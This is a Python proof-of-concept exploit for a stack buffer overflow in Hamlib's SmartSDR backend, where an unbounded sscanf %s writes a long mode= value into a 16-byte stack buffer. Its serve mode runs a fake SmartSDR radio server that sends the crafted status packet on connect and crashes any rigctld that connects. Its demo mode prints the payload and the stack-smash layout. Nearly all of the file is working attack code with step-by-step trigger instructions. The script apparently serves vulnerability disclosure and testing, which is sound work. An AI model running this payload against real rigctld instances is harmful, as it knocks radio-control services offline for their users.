#!/usr/bin/env python3
"""
PoC: VULN-06 — SmartSDR sscanf %s Stack Buffer Overflow → Segmentation Fault
File:  rigs/flexradio/smartsdr.c, lines 408, 431

== Vulnerability ==

smartsdr_parse_S() parses status (S) messages sent by a FlexRadio SmartSDR
radio over TCP. Two 16-byte buffers are declared on the stack:

    char mode[16];    // smartsdr.c:408
    char state[16];   // smartsdr.c:409

Incoming tokens are matched against format strings.  At line 431:

    else if (sscanf(p, "mode=%s\\n", mode) == 1)

The %s specifier has NO width limit.  A mode= value longer than 15 characters
overflows mode[16], smashing state[16], the stack canary, and the saved return
address in a single sscanf call.

== Stack layout in smartsdr_parse_S() (x86-64, GCC, no optimisation) ==

    Higher addresses
    ┌───────────────────────────────┐
    │  return address  (8 bytes)    │  ← overwritten at offset 48+ → SIGSEGV
    │  saved RBP       (8 bytes)    │  ← overwritten at offset 40+
    │  stack canary    (8 bytes)    │  ← overwritten at offset 32+ → SIGABRT
    │  state[16]                    │  ← overwritten at offset 16+
    │  mode[16]                     │  ← write starts HERE
    └───────────────────────────────┘
    Lower addresses

    With stack canary (GCC default): __stack_chk_fail() fires → SIGABRT
    Without canary (-fno-stack-protector):  corrupt return addr → SIGSEGV

Both outcomes crash (and kill) the rigctld process.

== Attack surface ==

The SmartSDR backend makes an OUTBOUND TCP connection from rigctld to the
radio at 127.0.0.1:4992 (default).  A malicious or compromised radio, or
an attacker who can MITM that TCP stream, can send a single crafted packet.
No authentication or encryption protects the SmartSDR TCP channel.

== Protocol recap ==

  Client → Server:  C<seq>|<command>\\n
  Server → Client:  S<seq>|<key>=<value>|…\\n   (status/unsolicited)
                    R<code>\\n                    (command response)

Hamlib's smartsdr_flush() loops reading lines until none remain.
Each line starting with 'S' is passed directly to smartsdr_parse_S().

== Usage ==

  Terminal 1 — start fake radio server:
      python3 poc_vuln06_smartsdr.py --serve

  Terminal 2 — connect rigctld using SmartSDR backend:
      rigctld -m 23005 -r 127.0.0.1:4992

  Model numbers:
      23005 = RIG_MODEL_SMARTSDR_A  (RIG_MAKE_MODEL(23,5) = 1000*23+5)
      23006 = RIG_MODEL_SMARTSDR_B  … etc.

  Expected result in terminal 2:
      Segmentation fault (core dumped)
      — or —
      Aborted (core dumped)     ← stack canary enabled (still a crash/DoS)

  To see the packet anatomy without running a server:
      python3 poc_vuln06_smartsdr.py --demo
"""

import argparse
import socket
import sys
import threading
import time

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

BANNER  = "[VULN-06 PoC] SmartSDR sscanf %s stack overflow"
PORT    = 4992          # hardcoded in smartsdr.c: #define DEFAULTPATH "127.0.0.1:4992"
BUFSIZE = 16            # sizeof(mode) = sizeof(state) = 16 in smartsdr_parse_S()
OVERFLOW_LEN = 64       # 64 bytes >> 16; overwrites state[], canary, RBP, ret addr

# ---------------------------------------------------------------------------
# Packet construction
#
# Format that Hamlib parses (smartsdr_parse_S, line 404):
#
#   S<seq>|<k1>=<v1>|<k2>=<v2>…\n
#
# We include a valid RF_frequency so priv->freqA is set to a nonzero value.
# smartsdr_open() loops calling smartsdr_transaction(rig, NULL) until
# priv->freqA != 0; setting it ensures the function returns rather than
# looping forever, which means smartsdr_parse_S IS called on our packet.
#
# The mode= value is OVERFLOW_LEN 'A' bytes, which sscanf writes + null
# into mode[16]:
#
#   sscanf("mode=AAAA…", "mode=%s\n", mode)   ← 65 bytes into 16-byte buf
# ---------------------------------------------------------------------------

PAYLOAD = (
    "S1"
    "|RF_frequency=14.225000"          # sets priv->freqA — keeps open() happy
    f"|mode={'A' * OVERFLOW_LEN}"      # overflows char mode[16]
    "\n"
).encode()


def log(msg: str) -> None:
    print(f"[*] {msg}", flush=True)


# ---------------------------------------------------------------------------
# Fake SmartSDR radio server
# ---------------------------------------------------------------------------

def handle_client(conn: socket.socket, addr: tuple) -> None:
    """
    Handle one rigctld connection.

    Strategy:
      1. Send the malicious packet immediately on connect.  It will sit in
         the kernel socket buffer and be consumed by the first call to
         network_flush2() inside smartsdr_flush().
      2. Also reply R0 + malicious packet to every command received, in case
         the first send races with the initial read.
    """
    log(f"Connection from {addr[0]}:{addr[1]}")
    log(f"Sending malicious S packet ({len(PAYLOAD)} bytes)…")

    try:
        # -- Phase 1: unsolicited send on connect --
        conn.sendall(PAYLOAD)
        log(f"Sent: {PAYLOAD!r}")

        # -- Phase 2: respond to every command rigctld sends --
        deadline = time.monotonic() + 8.0
        while time.monotonic() < deadline:
            conn.settimeout(0.3)
            try:
                data = conn.recv(4096)
                if not data:
                    log("rigctld closed connection (may have crashed)")
                    break
                log(f"Received command: {data!r}")
                # R0 tells Hamlib the command was accepted (retval=0)
                # The malicious S packet follows to trigger the overflow
                conn.sendall(b"R0\n" + PAYLOAD)
                log("Replied with R0 + malicious S packet")
            except socket.timeout:
                continue
            except (ConnectionResetError, BrokenPipeError):
                log("Connection reset — rigctld likely crashed (SIGSEGV/SIGABRT)")
                break

    except (ConnectionResetError, BrokenPipeError):
        log("Connection lost during initial send — rigctld may have crashed")
    finally:
        conn.close()


def serve(host: str, port: int) -> None:
    print(BANNER)
    log(f"Fake SmartSDR radio server starting on {host}:{port}")
    log(f"Overflow: mode={'A'*OVERFLOW_LEN!r} ({OVERFLOW_LEN} bytes → char mode[16])")
    log(f"Overflow amount: {OVERFLOW_LEN + 1 - BUFSIZE} bytes past end of mode[]")
    log("")
    log("In a second terminal run:")
    log(f"  rigctld -m 23005 -r {host}:{port}")
    log(f"  (23005 = RIG_MODEL_SMARTSDR_A)")
    log("")
    log("Expected crash: SIGSEGV or SIGABRT in rigctld")
    log("")

    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((host, port))
    srv.listen(5)
    log(f"Listening…")

    try:
        while True:
            conn, addr = srv.accept()
            threading.Thread(
                target=handle_client, args=(conn, addr), daemon=True
            ).start()
    except KeyboardInterrupt:
        log("Server stopped by user")
    finally:
        srv.close()


# ---------------------------------------------------------------------------
# Demo / analysis mode
# ---------------------------------------------------------------------------

def demo() -> None:
    print(BANNER)
    print()

    # ---- Packet breakdown ----
    print("=== Malicious packet ===")
    print(f"  Raw bytes : {PAYLOAD!r}")
    print()

    tokens = PAYLOAD.decode().rstrip("\n").split("|")
    print(f"  Tokens after strtok(s2, \"| \\\\n\"):")
    for i, tok in enumerate(tokens):
        print(f"    [{i}] {tok!r}")
    print()

    # ---- sscanf trace ----
    mode_token = next(t for t in tokens if t.startswith("mode="))
    mode_value = mode_token[len("mode="):]
    write_len  = len(mode_value) + 1   # +1 for NUL terminator

    print("=== sscanf overflow trace ===")
    print(f"  Call    : sscanf(\"{mode_token[:30]}…\", \"mode=%s\\\\n\", mode)")
    print(f"  Buffer  : char mode[{BUFSIZE}]  (on stack in smartsdr_parse_S)")
    print(f"  Written : {len(mode_value)} 'A' bytes + 1 NUL = {write_len} bytes")
    print(f"  Overflow: {max(0, write_len - BUFSIZE)} bytes past end of mode[]")
    print()

    # ---- Stack layout ----
    print("=== Stack smash layout (x86-64) ===")
    regions = [
        ("return address",  8,  48, "SIGSEGV on function return"),
        ("saved RBP",       8,  40, "frame pointer corrupted"),
        ("stack canary",    8,  32, "SIGABRT via __stack_chk_fail"),
        ("state[16]",      16,  16, "first overflowed neighbour"),
        ("mode[16]",       16,   0, "write starts here  ←"),
    ]
    print(f"  {'Region':<20} {'Size':>6}  {'Offset':>8}  Note")
    print(f"  {'-'*20} {'-'*6}  {'-'*8}  {'-'*35}")
    for name, size, offset, note in regions:
        hit = "  *** OVERWRITTEN ***" if offset < write_len else ""
        print(f"  {name:<20} {size:>6}  {offset:>8}  {note}{hit}")
    print()

    # ---- Expected outcome ----
    print("=== Expected crash ===")
    print("  With    stack canary (GCC default)  → SIGABRT  (__stack_chk_fail)")
    print("  Without stack canary (-fno-stack-protector) → SIGSEGV")
    print()
    print("  Both terminate rigctld.  All connected clients are dropped (DoS).")
    print()

    # ---- Trigger command ----
    print("=== How to trigger ===")
    print("  Terminal 1:  python3 poc_vuln06_smartsdr.py --serve")
    print("  Terminal 2:  rigctld -m 23005 -r 127.0.0.1:4992")


# ---------------------------------------------------------------------------
# Entry point
# ---------------------------------------------------------------------------

def main() -> None:
    parser = argparse.ArgumentParser(
        description="PoC for Hamlib SmartSDR sscanf %%s overflow (VULN-06)"
    )
    parser.add_argument(
        "--serve", action="store_true",
        help="Run fake SmartSDR radio server; crashes rigctld on connect"
    )
    parser.add_argument(
        "--demo", action="store_true",
        help="Analyse the malicious packet and stack layout without running a server"
    )
    parser.add_argument(
        "--host", default="127.0.0.1",
        help="Bind address (default: 127.0.0.1)"
    )
    parser.add_argument(
        "--port", type=int, default=PORT,
        help=f"Port to listen on (default: {PORT})"
    )
    args = parser.parse_args()

    if args.demo:
        demo()
    elif args.serve:
        serve(args.host, args.port)
    else:
        parser.print_help()
        print()
        print("Quick start:")
        print("  python3 poc_vuln06_smartsdr.py --demo              # analyse packet")
        print("  python3 poc_vuln06_smartsdr.py --serve             # run fake server")
        print("  rigctld -m 23005 -r 127.0.0.1:4992                # connect rigctld")


if __name__ == "__main__":
    main()
